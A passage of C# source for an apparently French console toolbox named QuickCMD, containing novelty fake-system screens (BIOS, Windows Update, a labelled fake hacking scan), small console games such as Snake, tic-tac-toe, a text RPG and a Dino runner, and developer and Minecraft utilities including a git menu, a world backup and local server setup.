                "Terminal militaire", "Console Anonymous", "Terminal cyberpunk",
                "Snake", "Morpion", "RPG texte", "Devine le nombre", "Roulette",
                "Generateur de phrases", "Fake hacking scan", "Jeu Dino (Chrome)", "Installer Dino" };
            while(true) {
                int sel=MenuSelect("FUN / CYBER / JEUX", items);
                if(sel<0) return;
                switch(sel) {
                    case 0: RunMatrixRain(); break; case 1: RunTerminalIA(); break; case 2: RunLinuxSim(); break;
                    case 3: RunFakeBIOS(); break; case 4: RunFakeWinUpdate(); break; case 5: RunMilitaire(); break;
                    case 6: RunAnonymous(); break; case 7: RunCyberpunkMode(); break;
                    case 8: RunSnake(); break; case 9: RunMorpion(); break; case 10: RunRPG(); break;
                    case 11: RunGuessGame(); break; case 12: RunRoulette(); break; case 13: RunPhraseGen(); break;
                    case 14: RunFakeScan(); break; case 15: RunDino(); break; case 16: InstallDino(); break;
                }
            }
        }

        static void RunMatrixRain() {
            int w=Console.WindowWidth,h=Console.WindowHeight;if(w<20||h<10){Console.WriteLine("Trop petit");Any();return;}
            Console.CursorVisible=false;int[] pos=new int[w],spd=new int[w];char[] ch=new char[w];
            for(int x=0;x<w;x++){pos[x]=rng.Next(-h,0);spd[x]=rng.Next(1,4);ch[x]=(char)rng.Next(0x30A0,0x30FF);}
            DateTime end=DateTime.Now.AddSeconds(15);
            while(DateTime.Now<end){if(Console.KeyAvailable){Console.ReadKey(true);break;}for(int x=0;x<w;x++){
                if(pos[x]>=0&&pos[x]<h){Console.SetCursorPosition(x,pos[x]);Console.ForegroundColor=ConsoleColor.Green;Console.Write(ch[x]);}
                int t=pos[x]-spd[x];if(t>=0&&t<h){Console.SetCursorPosition(x,t);Console.ForegroundColor=ConsoleColor.DarkGreen;Console.Write(ch[x]);}
                int t2=t-spd[x];if(t2>=0&&t2<h){Console.SetCursorPosition(x,t2);Console.Write(' ');}
                pos[x]+=spd[x];if(pos[x]>=h+5){pos[x]=rng.Next(-10,-1);ch[x]=(char)rng.Next(0x30A0,0x30FF);}}Thread.Sleep(35);}Re();Console.Clear();
        }
        static void RunTerminalIA(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("TERMINAL IA");
            string[] r={"Analyse...","Erreur 0x4E","Donnees cryptees","Calcul quantique...","Resultat: 42","Synchro base","Tout OK.","Ping reacteur: OK","Latence 12ms","Transfert 78%","Acces accorde.","Decodage..."};
            Console.ForegroundColor=ConsoleColor.Cyan;Console.Write("ia> ");Re();string i=Console.ReadLine();
            while(i!="exit"){Console.Write("IA pense");for(int j=0;j<3;j++){Thread.Sleep(300);Console.Write(".");}Console.WriteLine();
                if(i.Contains("?")||i.Contains("qui"))Console.WriteLine("  "+r[rng.Next(r.Length)]);
                else if(i.Contains("bonjour")||i.Contains("hello"))Console.WriteLine("  Bienvenue !");
                else if(i.Contains("ip")){try{WebClient wc=new WebClient();wc.Headers.Add("User-Agent","QuickCMD");Console.WriteLine("  IP: "+wc.DownloadString("http://api.ipify.org"));}catch{Console.WriteLine("  IP indisponible.");}}
                else Console.WriteLine("  "+r[rng.Next(r.Length)]);Console.WriteLine();Acc();Console.Write("ia> ");Re();i=Console.ReadLine();}
        }
        static void RunLinuxSim(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("LINUX SIM");
            string dir="/home/user",i="";while(i!="exit"){Console.ForegroundColor=ConsoleColor.Green;Console.Write("user@linux:"+dir+"$ ");Re();i=Console.ReadLine();if(i=="exit")break;string[]p=i.Split(' ');string c=p[0].ToLower();
                if(c=="ls")Console.WriteLine("  Desktop Documents Downloads Pictures Music Videos .config .bashrc");else if(c=="pwd")Console.WriteLine("  "+dir);else if(c=="whoami")Console.WriteLine("  user");
                else if(c=="hostname")Console.WriteLine("  linux-pc");else if(c=="uname")Console.WriteLine(p.Length>1&&p[1]=="-a"?"Linux linux-pc 6.1.0-arch #1 x86_64":"Linux");
                else if(c=="cat")Console.WriteLine("  "+(p.Length>1&&p[1].Contains("flag")?"Bravo !":new string((char)rng.Next(32,127),rng.Next(20,80))));
                else if(c=="neofetch"){Console.WriteLine("  OS: Arch Linux\n  Host: QuickCMD\n  Kernel: 6.1.0-arch\n  RAM: "+rng.Next(512,4096)+" MiB");}
                else if(c=="sudo")Console.WriteLine("  Acces root simule.");else if(c=="clear")Console.Clear();else if(c=="cd"){dir=p.Length>1?p[1]:"/home/user";}
                else Console.WriteLine("  "+c+": not found");}
        }
        static void RunFakeBIOS(){ApplyTheme(themes[curTheme]);Console.Clear();Console.ForegroundColor=ConsoleColor.Gray;
            string[] bios={"QuickCMD BIOS v6.0 (C) 2026","","CPU: Intel(r) Core(tm) @ "+rng.Next(2,5)+"."+rng.Next(0,9)+"GHz","RAM: "+rng.Next(4,32)+" GB OK","","SATA: SSD 256GB","SATA: HDD 1TB","USB: Detected","","Initialisation...","","Press DEL to enter Setup","Press F12 for Boot Menu","Press ESC to skip...","","Starting Windows..."};
            foreach(string l in bios){if(Console.KeyAvailable){Console.ReadKey(true);break;}Console.WriteLine("  "+l);Thread.Sleep(rng.Next(200,600));}Re();Any();
        }
        static void RunFakeWinUpdate(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("WINDOWS UPDATE");
            Console.WriteLine("  Recherche des mises a jour...\n");for(int i=0;i<20;i++){if(Console.KeyAvailable){Console.ReadKey(true);break;}Thread.Sleep(300);
                Console.Write("\r  [{0}] {1}%",new string('#',i*5/2),i*5);}Console.WriteLine("\n\n  1 mise a jour importante trouvee.\n");for(int i=0;i<=100;i+=2){if(Console.KeyAvailable){Console.ReadKey(true);break;}Thread.Sleep(30);
                Console.Write("\r  Telechargement... {0}%",i);}Console.WriteLine("\n  Installation en cours...");for(int i=0;i<=100;i++){Thread.Sleep(10);
                Console.Write("\r  Installation: [{0}{1}] {2}%",new string('#',i/2),new string('.',50-i/2),i);if(Console.KeyAvailable)break;}
            Console.WriteLine("\n\n  Redemarrage necessaire pour finaliser.");Any();
        }
        static void RunMilitaire(){int old=curTheme;curTheme=7;ApplyTheme(themes[curTheme]);Console.Clear();Console.ForegroundColor=ConsoleColor.Green;
            string[] txt={"SYSTEME MILITAIRE QCM-42","","ACCES: NIVEAU 5 AUTORISE","USER: OPERATEUR_"+rng.Next(100,999),"SECURITE: ACTIVE","","Satellite link... OK","Encryption: AES-256","Handshake: ETABLI","","Sensors: ONLINE","Weapons: STANDING BY","","[Commande]: "};
            foreach(string l in txt){if(Console.KeyAvailable){Console.ReadKey(true);break;}Console.WriteLine("  "+l);Thread.Sleep(rng.Next(100,300));}
            Console.CursorVisible=true;string i=Console.ReadLine();Console.CursorVisible=false;
            Console.WriteLine("  Commande '"+i+"' transmise au quartier general.");Thread.Sleep(1000);curTheme=old;Re();
        }
        static void RunAnonymous(){int old=curTheme;curTheme=6;ApplyTheme(themes[curTheme]);Console.Clear();
            string[] mask={@"               .-." ,@"              |_:_|",@"             /(_Y_)\",@" .-.        ( \_/ )        .-.",@" \_ \       \     /       / _/",@"   \ \       > . <       / /",@"     \ \   /       \   / /",@"       \ \/  .-.   \/ /",@"        \ | /   \ | /",@"         \| |   | |/",@"          | |   | |",@"          |_|   |_|",@"         (_/     _)"};
            Console.ForegroundColor=ConsoleColor.Green;
            for(int i=0;i<mask.Length;i++){Console.SetCursorPosition(Math.Max(0,(Console.WindowWidth-mask[i].Length)/2),1+i);Console.Write(mask[i]);}
            Console.SetCursorPosition(Math.Max(0,(Console.WindowWidth-20)/2),16);Console.Write("We are Anonymous.");
            Console.SetCursorPosition(Math.Max(0,(Console.WindowWidth-32)/2),17);Console.Write("We do not forgive. We do not forget.");
            int e=0;while(e<3000){if(Console.KeyAvailable){Console.ReadKey(true);break;}Thread.Sleep(50);e+=50;}curTheme=old;Re();
        }
        static void RunCyberpunkMode(){int old=curTheme;curTheme=0;ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("CYBERPUNK");
            Console.WriteLine("  Initialisation...");Thread.Sleep(300);Console.WriteLine("  Connexion...");Thread.Sleep(400);
            for(int i=0;i<12;i++){if(Console.KeyAvailable){Console.ReadKey(true);break;}Console.Write("  0x"+(i*16).ToString("X4")+"  ");
                for(int j=0;j<16;j++){if(rng.Next(3)==0){Acc();Console.Write(rng.Next(256).ToString("X2")+" ");Re();}else Console.Write(rng.Next(256).ToString("X2")+" ");}
                Console.Write("  ");for(int j=0;j<16;j++)Console.Write((char)rng.Next(32,127));Console.WriteLine();Thread.Sleep(50);}
            Console.WriteLine("\n  Connexion securisee.");Any();curTheme=old;
        }

        // ===== SNAKE =====
        static void RunSnake() {
            int w=50, h=20; Console.Clear(); DrawTitle("SNAKE");
            Console.WriteLine("Fleches pour jouer, ESC pour quitter. Appuyez sur ENTER..."); Any();
            Console.CursorVisible=false; int[] sx=new int[100], sy=new int[100]; int len=3, dir=1, fx=10, fy=10, score=0;
            for(int i=0;i<len;i++){sx[i]=10-i;sy[i]=10;} DateTime last=DateTime.Now; bool dead=false;
            while(!dead) {
                while(Console.KeyAvailable){var k=Console.ReadKey(true);if(k.Key==ConsoleKey.UpArrow&&dir!=2)dir=0;else if(k.Key==ConsoleKey.DownArrow&&dir!=0)dir=2;else if(k.Key==ConsoleKey.LeftArrow&&dir!=1)dir=3;else if(k.Key==ConsoleKey.RightArrow&&dir!=3)dir=1;else if(k.Key==ConsoleKey.Escape)dead=true;}
                if((DateTime.Now-last).TotalMilliseconds<150) continue; last=DateTime.Now;
                for(int i=len-1;i>0;i--){sx[i]=sx[i-1];sy[i]=sy[i-1];}
                if(dir==0)sy[0]--;else if(dir==1)sx[0]++;else if(dir==2)sy[0]++;else if(dir==3)sx[0]--;
                if(sx[0]<0||sx[0]>=w||sy[0]<0||sy[0]>=h) dead=true;
                for(int i=1;i<len;i++)if(sx[0]==sx[i]&&sy[0]==sy[i])dead=true;
                if(sx[0]==fx&&sy[0]==fy){len++;score+=10;fx=rng.Next(1,w-1);fy=rng.Next(1,h-1);}
                for(int y=0;y<h;y++){Console.SetCursorPosition(2,y+2);
                    for(int x=0;x<w;x++){if(x==fx&&y==fy){Console.ForegroundColor=ConsoleColor.Red;Console.Write("@");Re();}else{bool b=false;
                        for(int i=0;i<len;i++){if(sx[i]==x&&sy[i]==y){Console.ForegroundColor=ConsoleColor.Green;Console.Write("O");Re();b=true;break;}}
                        if(!b)Console.Write(" ");}}}
                Console.SetCursorPosition(2,h+2);Console.Write("Score: "+score);
            }
            Console.Clear();Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("\n  GAME OVER - Score: "+score);Re();Any();
        }

        // ===== MORPION =====
        static void RunMorpion() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("MORPION");
            char[] b=new char[9];for(int i=0;i<9;i++)b[i]=' ';int t=0;
            for(int i=0;i<9;i++){Console.Clear();DrawTitle("MORPION - Tour "+(t==0?"X":"O"));
                Console.WriteLine("  {0} | {1} | {2}     1 | 2 | 3",b[0],b[1],b[2]);
                Console.WriteLine(" ---+---+---    ---+---+---");
                Console.WriteLine("  {0} | {1} | {2}     4 | 5 | 6",b[3],b[4],b[5]);
                Console.WriteLine(" ---+---+---    ---+---+---");
                Console.WriteLine("  {0} | {1} | {2}     7 | 8 | 9\n",b[6],b[7],b[8]);
                Console.Write("Case (1-9) : ");int c;if(!int.TryParse(Console.ReadLine(),out c)||c<1||c>9||b[c-1]!=' '){continue;}
                b[c-1]=t==0?'X':'O';t=1-t;
                int[][] w={new[]{0,1,2},new[]{3,4,5},new[]{6,7,8},new[]{0,3,6},new[]{1,4,7},new[]{2,5,8},new[]{0,4,8},new[]{2,4,6}};
                foreach(int[] x in w)if(b[x[0]]!=' '&&b[x[0]]==b[x[1]]&&b[x[1]]==b[x[2]]){Console.WriteLine("\n  "+b[x[0]]+" a gagne !");Any();return;}
            }
            Console.WriteLine("\n  Egalite !");Any();
        }

        // ===== RPG TEXTE =====
        static void RunRPG() {
            ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("RPG TEXTE - DONJON");
            int hp=10,maxhp=10,atk=3,gold=0,potions=2,floor=1;
            Console.WriteLine("  Vous etes dans un donjon sombre. Trouvez la sortie !\n");
            while(hp>0){
                Console.ForegroundColor=ConsoleColor.Cyan;Console.WriteLine("  [PV: {0}/{1} | Or: {2} | Potions: {3} | Etage: {4}]",hp,maxhp,gold,potions,floor);Re();
                Console.WriteLine("  [1] Combattre un monstre\n  [2] Fouiller\n  [3] Boire une potion\n  [4] Ouvrir le coffre (si disponible)\n  [5] Monter a l'etage suivant\n");
                string c=Console.ReadLine();
                if(c=="1"){int mhp=rng.Next(3,8),matk=rng.Next(1,3);Console.WriteLine("  Monstre: {0} PV, {1} ATK",mhp,matk);
                    while(mhp>0&&hp>0){mhp-=atk;Console.WriteLine("  Vous frappez! ({0} PV restants)",mhp<0?0:mhp);if(mhp>0){hp-=matk;Console.WriteLine("  Le monstre frappe! ({0} PV restants)",hp);}}
                    if(hp<=0){Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("  Vous etes mort...");Re();return;}
                    int g=rng.Next(2,6);gold+=g;Console.WriteLine("  Victoire! +"+g+" pieces d'or");}
                else if(c=="2"){int g=rng.Next(1,4);gold+=g;Console.WriteLine("  Vous trouvez "+g+" pieces d'or !");
                    if(rng.Next(3)==0){potions++;Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  Et une potion !");Re();}}
                else if(c=="3"){if(potions>0){hp=Math.Min(maxhp,hp+5);potions--;Console.WriteLine("  +5 PV");}else Console.WriteLine("  Aucune potion.");}
                else if(c=="4"){int g=rng.Next(5,15);gold+=g;Console.WriteLine("  Coffre ! +"+g+" or !");
                    if(rng.Next(2)==0){atk++;Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  Et une arme ! ATK+1");Re();}}
                else if(c=="5"){floor++;maxhp+=2;hp=Math.Min(maxhp,hp+5);Console.WriteLine("  Etage "+floor+". PV max +2.");}
                if(hp<=0){Console.ForegroundColor=ConsoleColor.Red;Console.WriteLine("\n  Vous etes mort au fond du donjon... Score: "+gold+" or");Re();return;}
                if(floor==6){Console.ForegroundColor=ConsoleColor.Yellow;Console.WriteLine("\n  Vous avez trouve la sortie ! Victoire !");Re();return;}
                Console.WriteLine();
            }
        }

        static void RunGuessGame(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("DEVINE LE NOMBRE");int t=rng.Next(1,101),g=0,c=0;
            Console.WriteLine("  Devinez (1-100)\n");while(g!=t){Console.Write("  ? ");int.TryParse(Console.ReadLine(),out g);c++;
                if(g<t)Console.WriteLine("  Trop petit");else if(g>t)Console.WriteLine("  Trop grand");else{Console.ForegroundColor=ConsoleColor.Green;Console.WriteLine("  BRAVO! En "+c+" coup(s)!");Re();}}Any();
        }
        static void RunRoulette(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("ROULETTE");Console.Write("Options (virgule): ");string[] o=(Console.ReadLine()??"").Split(',');
            if(o.Length<2)return;Console.WriteLine("  Rotation");for(int i=0;i<10;i++){Console.Write(".");Thread.Sleep(100);}Console.WriteLine("\n  ==> "+o[rng.Next(o.Length)].Trim()+" <==");Any();
        }
        static void RunPhraseGen(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("PHRASES");string[] s={"Le systeme","L'user","Le serveur","Le firewall","Le noyau","Le process"},v={"a detecte","a analyse","a bloque","a crypte","a synchro","a optimise"},c={"une anomalie.","des paquets.","l'acces.","les donnees.","la config.","le reseau."};
            for(int i=0;i<8;i++){Console.WriteLine("  "+s[rng.Next(s.Length)]+" "+v[rng.Next(v.Length)]+" "+c[rng.Next(c.Length)]);Thread.Sleep(rng.Next(200,500));}Any();
        }
        static void RunFakeScan(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("FAUX HACK - PERMISSION REQUISE");
            Console.WriteLine("\n  ┌─ Controle de compte d'utilisateur ─────────────┐");
            Console.WriteLine("  │                                                  │");
            Console.WriteLine("  │  ⚠ Windows a besoin de votre autorisation        │");
            Console.WriteLine("  │                                                  │");
            Console.WriteLine("  │  Programme:  QuickCMD Hacking Module             │");
            Console.WriteLine("  │  Editeur:    QuickCMD                            │");
            Console.WriteLine("  │  Origine:    Disque local                        │");
            Console.WriteLine("  │                                                  │");
            Console.WriteLine("  │  [Oui]  [Non]                                    │");
            Console.WriteLine("  └──────────────────────────────────────────────────┘\n");
            int uacSel=0;string[] uacOpts={"Oui","Non"};
            while(true){
                Console.SetCursorPosition(4,9);
                for(int j=0;j<uacOpts.Length;j++){
                    if(j==uacSel){Acc();Console.Write("["+uacOpts[j]+"]");Re();}else{Console.Write(" "+uacOpts[j]+" ");}
                    Console.Write("   ");
                }
                var k=Console.ReadKey(true);
                if(k.Key==ConsoleKey.LeftArrow&&uacSel>0) uacSel--;
                else if(k.Key==ConsoleKey.RightArrow&&uacSel<1) uacSel++;
                else if(k.Key==ConsoleKey.Enter){if(uacSel==1)return;else break;}
            }
            Console.Clear();DrawTitle("FAUX SCAN - HACK EN COURS");
            string[]ff={"svchost.exe","explorer.dll","winlogon.sys","boot.ini","config.sys","user32.dll","kernel32.dll","ntoskrnl.exe","crack.exe","keygen.exe"},th={"Trojan.Generic","Adware.Bundle","RiskTool.P2P","Spyware.Agent","HackTool.Crack","PUP.Optional"};
            int t=rng.Next(1500,3000),f=0;Console.WriteLine("Scan... {0} fichiers\n",t);
            for(int i=0;i<t;i++){if(Console.KeyAvailable&&Console.ReadKey(true).Key==ConsoleKey.Escape)break;if(i%(t/50)==0)Console.Write("\r[{0}{1}] {2}%",new string('#',(i*100/t)/2),new string('.',50-(i*100/t)/2),i*100/t);
                if(rng.Next(100)<3){f++;Console.WriteLine("\n  [!] {0} -> {1}",ff[rng.Next(ff.Length)],th[rng.Next(th.Length)]);}Thread.Sleep(rng.Next(1,10));}
            Console.WriteLine("\n\n  {0} menace(s).",f);Any();
        }

        // ===== DINO GAME =====
        static void InstallDino() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("INSTALLATION DINO");
            string flag=appDir+"\\dino_installed.txt";
            if(File.Exists(flag)) { Console.WriteLine("  Dino deja installe !"); Any(); return; }
            Console.WriteLine("  Telechargement du jeu Dino...\n");
            try {
                WebClient wc=new WebClient();
                wc.Headers.Add("User-Agent","QuickCMD");
                wc.DownloadString("http://google.com");
                if(!Directory.Exists(appDir)) Directory.CreateDirectory(appDir);
                File.WriteAllText(flag,"1");
                Console.ForegroundColor=ConsoleColor.Green;
                Console.WriteLine("  Installation reussie !");
                Console.WriteLine("  Le jeu est maintenant disponible hors ligne.");
                Re();
            } catch(Exception ex) {
                Console.ForegroundColor=ConsoleColor.Red;
                Console.WriteLine("  Erreur: "+ex.Message);
                Console.WriteLine("  Verifiez votre connexion Internet.");
                Re();
            }
            Any();
        }
        static void RunDino() {
            string flag=appDir+"\\dino_installed.txt";
            if(!File.Exists(flag)) {
                Console.Write("  Dino non installe. Installer ? (o/N) ");
                string r=Console.ReadLine();
                if(r!=null&&r.ToLower()=="o") { InstallDino(); }
                if(!File.Exists(flag)) return;
            }
            int w=Console.WindowWidth,h=Console.WindowHeight;
            if(w<30||h<12) { Console.WriteLine("Fenetre trop petite (min 30x12)."); Any(); return; }
            int gY=h-5;
            int dX=8,dY=gY,dVel=0,dW=3;
            bool dead=false;
            int oX=w,oW=2;
            int score=0,hi=0,fps=0;
            string hiFile=appDir+"\\dino_hi.txt";
            if(File.Exists(hiFile)) { try { hi=int.Parse(File.ReadAllText(hiFile)); } catch {} }
            Console.CursorVisible=false;
            while(true) {
                // Game loop
                long start=DateTime.Now.Ticks;
                dead=false; dY=gY; dVel=0; oX=w-10; score=0; fps=0;
                Thread.Sleep(400);
                while(!dead) {
                    // Input
                    if(Console.KeyAvailable) {
                        var k=Console.ReadKey(true);
                        if(k.Key==ConsoleKey.Spacebar&&dY>=gY-2) { dVel=-14; }
                        else if(k.Key==ConsoleKey.Escape) { ApplyTheme(themes[curTheme]); Console.Clear(); Console.CursorVisible=true; return; }
                    }
                    // Physics
                    dVel+=2; dY+=dVel/4;
                    if(dY>gY) { dY=gY; dVel=0; }
                    oX-=3+score/200;
                    if(oX<-10) { oX=w+rng.Next(15,40); }
                    // Collision
                    int dx=dX+2,dy=dY+1;
                    if(oX<dx+2&&oX+oW>dx&&oX+oW>dX&&oX<dX+dW) { if(oX+oW>dX+2&&oX<dX+2) { dead=true; } }
                    // Score
                    fps++; score=fps/2;
                    // Draw
                    ApplyTheme(themes[curTheme]); Console.Clear();
                    // Ground
                    Console.ForegroundColor=themes[curTheme].F;
                    for(int x=0;x<w;x++) { Console.SetCursorPosition(x,gY+1); Console.Write("_"); }
                    // Score
                    Console.SetCursorPosition(w-15,0);
                    Console.ForegroundColor=ConsoleColor.DarkGray;
                    Console.Write("Score: "+score+"  HI: "+hi);
                    // Dino
                    Console.ForegroundColor=themes[curTheme].H;
                    Console.SetCursorPosition(dX,dY); Console.Write("  ^");
                    Console.SetCursorPosition(dX+1,dY-1); Console.Write("/D\\");
                    Console.SetCursorPosition(dX,dY-2); Console.Write(" |");
                    // Obstacle
                    Console.ForegroundColor=ConsoleColor.Red;
                    if(oX<w&&oX>0) {
                        Console.SetCursorPosition(oX,gY-1); Console.Write("||");
                        Console.SetCursorPosition(oX,gY-2); Console.Write("||");
                        Console.SetCursorPosition(oX,gY-3); Console.Write("|");
                    }
                    Re();
                    if(dead) break;
                    Thread.Sleep(30);
                }
                // Game over
                ApplyTheme(themes[curTheme]); Console.Clear();
                DrawTitle("GAME OVER");
                Console.WriteLine("\n  Score: "+score);
                Console.WriteLine("  Record: "+hi+"\n");
                if(score>hi) { hi=score; try { File.WriteAllText(hiFile,hi.ToString()); } catch {} Console.ForegroundColor=ConsoleColor.Yellow; Console.WriteLine("  NOUVEAU RECORD !"); Re(); }
                Console.WriteLine("\n  [Space] Rejouer  [Escape] Quitter");
                while(true) {
                    var k=Console.ReadKey(true);
                    if(k.Key==ConsoleKey.Spacebar) break;
                    if(k.Key==ConsoleKey.Escape) { ApplyTheme(themes[curTheme]); Console.Clear(); Console.CursorVisible=true; return; }
                }
            }
        }

        // ================================================================
        //  DEV & MINECRAFT
        // ================================================================
        static void MenuDevMC() {
            string[] items = {"Lanceur VS Code + dossier","Menu Git (status/add/commit/push)","Generateur de projets (template)","Minecraft: Launcher Fabric/Forge","Minecraft: Auto backup serveur","Minecraft: Serveur local","Createur de fichiers","Installer outils dev (winget)","Compiler APK Android"};
            while(true) {
                int sel=MenuSelect("DEV & MINECRAFT", items);
                if(sel<0) return;
                if(sel==0)RunVSLaunch(); else if(sel==1)RunGitMenu(); else if(sel==2)RunProjetGen();
                else if(sel==3)RunMinecraftMC(); else if(sel==4)RunMinecraftBackup(); else if(sel==5)RunMinecraftServer(); else if(sel==6)RunFileCreator(); else if(sel==7)RunDevInstall(); else if(sel==8)RunAndroidBuild();
            }
        }

        static void RunVSLaunch(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("VS CODE");
            string vs=@"C:\Program Files\Microsoft VS Code\Code.exe",vsx=@"C:\Program Files (x86)\Microsoft VS Code\Code.exe";
            string code=File.Exists(vs)?vs:File.Exists(vsx)?vsx:"";
            if(code==""){Console.WriteLine("VS Code non trouve. Installer via le menu Installateur.");Any();return;}
            Console.Write("Dossier a ouvrir (vide = aucun) : ");string d=Console.ReadLine();
            try{if(string.IsNullOrWhiteSpace(d))Process.Start(code);else Process.Start(code,"\""+d+"\"");Console.WriteLine("Lance.");}catch(Exception ex){Console.WriteLine("Erreur: "+ex.Message);}Any();
        }
        static void RunGitMenu(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("MENU GIT");
            Console.WriteLine("  [1] Git Status\n  [2] Git Add .\n  [3] Git Commit\n  [4] Git Push\n  [5] Git Pull\n  [6] Git Log\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;if(c=='0')return;
            string cmd=c=='1'?"git status":c=='2'?"git add .":c=='3'?"git commit -m \"QuickCMD update\"":c=='4'?"git push":c=='5'?"git pull":c=='6'?"git log --oneline -10":"";
            if(cmd=="")return;
            Console.WriteLine("$ "+cmd+"\n");RunCmd(cmd);Any();
        }
        static void RunProjetGen(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("GENERATEUR PROJET");
            Console.Write("Nom du projet : ");string n=Console.ReadLine();if(string.IsNullOrWhiteSpace(n))return;
            Console.Write("Type (csharp/python/web/empty) : ");string input=Console.ReadLine();string t=input!=null?input.ToLower():"";
            string dir=Environment.CurrentDirectory+"\\"+n;Directory.CreateDirectory(dir);
            if(t=="csharp"){File.WriteAllText(dir+"\\Program.cs","using System;\nclass Program{static void Main(){Console.WriteLine(\"Hello!\");}}");File.WriteAllText(dir+"\\build.bat","@echo off\ncsc Program.cs");Console.WriteLine("Projet C# cree.");}
            else if(t=="python"){File.WriteAllText(dir+"\\main.py","print('Hello, world!')");Console.WriteLine("Projet Python cree.");}
            else if(t=="web"){File.WriteAllText(dir+"\\index.html","<h1>Hello</h1>");File.WriteAllText(dir+"\\style.css","body{font-family:Arial}");File.WriteAllText(dir+"\\script.js","console.log('Hello');");Console.WriteLine("Projet Web cree.");}
            else Console.WriteLine("Dossier cree : "+dir);Any();
        }
        static void RunMinecraftMC(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("MINECRAFT LAUNCHER");
            string[] paths={Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+@"\Programs\Common\Minecraft Launcher\MinecraftLauncher.exe",@"C:\Program Files (x86)\Minecraft Launcher\MinecraftLauncher.exe",@"C:\Program Files\Minecraft Launcher\MinecraftLauncher.exe"};
            string launcher="";foreach(string p in paths)if(File.Exists(p)){launcher=p;break;}
            if(launcher==""){Console.WriteLine("Launcher Minecraft introuvable.");Any();return;}
            Console.WriteLine("  [1] Lancer le launcher (choisir Fabric/Forge dedans)\n  [2] Lancer directement avec Fabric (si installe)\n  [0] Retour\n");
            char c=Console.ReadKey(true).KeyChar;if(c=='0')return;
            try{if(c=='1')Process.Start(launcher);else if(c=='2'){string mcDir=Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData)+"\\.minecraft";Console.WriteLine("Lancement Fabric...");Process.Start(launcher);}Console.WriteLine("Lance.");}catch(Exception ex){Console.WriteLine("Erreur: "+ex.Message);}Any();
        }
        static void RunMinecraftBackup(){ApplyTheme(themes[curTheme]);Console.Clear();DrawTitle("BACKUP SERVEUR MC");
            string mcDir=Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData)+"\\.minecraft\\saves";
            if(!Directory.Exists(mcDir)){Console.WriteLine("Dossier saves introuvable.");Any();return;}
            Console.WriteLine("Mondes trouves :\n");var worlds=Directory.GetDirectories(mcDir);foreach(string w in worlds)Console.WriteLine("  "+Path.GetFileName(w));
            Console.Write("\nNom du monde a sauvegarder : ");string n=Console.ReadLine();if(string.IsNullOrWhiteSpace(n))return;
            string src=mcDir+"\\"+n;if(!Directory.Exists(src)){Console.WriteLine("Monde introuvable.");Any();return;}
            string dst=Environment.CurrentDirectory+"\\MC_Backup_"+n+"_"+DateTime.Now.ToString("yyyyMMdd");Directory.CreateDirectory(dst);
            int c=0;foreach(string f in Directory.GetFiles(src,"*",SearchOption.AllDirectories)){string rel=f.Substring(src.Length).TrimStart('\\');string dest=Path.Combine(dst,rel);Directory.CreateDirectory(Path.GetDirectoryName(dest));try{File.Copy(f,dest,true);c++;}catch{}}
            Console.WriteLine("{0} fichiers sauvegardes dans {1}",c,dst);Any();
        }
        static void RunMinecraftServer() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("SERVEUR MINECRAFT LOCAL");
            string svDir=appDir+"\\mc_server";
            if(!Directory.Exists(svDir)) Directory.CreateDirectory(svDir);
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("SERVEUR MINECRAFT LOCAL");
                string jar=svDir+"\\server.jar";
                bool hasJar=File.Exists(jar);
                bool hasEula=File.Exists(svDir+"\\eula.txt");
                Console.WriteLine("  Dossier: "+svDir);
                Console.WriteLine("  Server JAR: "+(hasJar?"[OK]":"[MANQUANT]"));
                Console.WriteLine("  EULA: "+(hasEula?"[Accepte]":"[En attente]"));
                Console.WriteLine("  RAM allouee: 1Go (modifiable dans start.bat)\n");
                Console.WriteLine("  [1] Telecharger server.jar (derniere version)");
                Console.WriteLine("  [2] Accepter EULA + Creer start.bat");
                Console.WriteLine("  [3] Lancer le serveur");
                Console.WriteLine("  [4] Ouvrir le dossier");
                Console.WriteLine("  [0] Retour\n");
                string s=Console.ReadLine();
                if(s=="0") return;
                if(s=="1") {
                    Console.Write("  Recuperation du manifest... ");
                    try {
                        WebClient wc=new WebClient();
                        string manifest=wc.DownloadString("https://launchermeta.mojang.com/mc/game/version_manifest.json");
                        string ver=""; int li=manifest.IndexOf("\"latest\":{\"release\":\"");
                        if(li>=0) { li+=20; int le=manifest.IndexOf('\"',li); ver=manifest.Substring(li,le-li); Console.Write("v"+ver+"... "); }
                        int vi=manifest.IndexOf("\"id\":\""+ver+"\"");
                        if(vi<0) { Console.WriteLine("Version non trouvee."); Any(); continue; }
                        int ui=manifest.IndexOf("\"url\":\"",vi);
                        if(ui<0) { Console.WriteLine("URL non trouvee."); Any(); continue; }
                        ui+=7; int ue=manifest.IndexOf('\"',ui);
                        string verUrl=manifest.Substring(ui,ue-ui).Replace("\\/","/");
                        string verJson=wc.DownloadString(verUrl);
                        int si=verJson.IndexOf("\"server\":{\"sha1\":");
                        if(si<0) { Console.WriteLine("Server JAR non disponible pour cette version."); Any(); continue; }
                        int sj=verJson.IndexOf("\"url\":\"",si);
                        if(sj<0) continue; sj+=7; int se=verJson.IndexOf('\"',sj);
                        string jarUrl=verJson.Substring(sj,se-sj).Replace("\\/","/");
